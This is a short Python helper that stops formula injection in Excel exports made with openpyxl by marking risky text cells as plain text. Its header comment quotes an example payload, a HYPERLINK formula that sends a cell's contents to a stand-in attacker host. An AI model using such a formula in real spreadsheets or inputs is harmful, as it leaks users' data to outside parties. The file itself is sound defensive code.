# app/utils/excel_safe.py - stop "formula injection" in Excel downloads (VAPT fix, 1 Dec 2026).
#
# openpyxl turns any text that starts with "=" into a live formula, and Excel also
# re-reads "+", "-", "@" as formulas when a cell is edited. Users type free text that
# ends up in exports (batch numbers, remarks, names, reasons, even the username tried
# on a failed login), so a value such as
#     =HYPERLINK("https://evil.example/?d="&B2, "Click")
# would become a working link when an IT Admin opens the export.
#
# neutralize_formulas(wb) runs just before wb.save(): every text cell that starts with
# = + - @ (or a tab / carriage return) is stored as plain text with Excel's hidden
# apostrophe (quotePrefix), so it is shown exactly as typed and never calculated.
# Numbers and dates are not touched (a negative number stays a number).
#
# Use skip_sheets for sheets that carry formulas on purpose (the dropdown template).
RISKY_FIRST = ("=", "+", "-", "@", "\t", "\r")


def neutralize_formulas(wb, skip_sheets=()) -> int:
    """Make every risky text cell inert. Returns how many cells were changed."""
    changed = 0
    for ws in wb.worksheets:
        if ws.title in skip_sheets:
            continue
        for row in ws.iter_rows():
            for c in row:
                v = c.value
                if isinstance(v, str) and v.startswith(RISKY_FIRST):
                    c.data_type = "s"
                    c.quotePrefix = True
                    changed += 1
    return changed
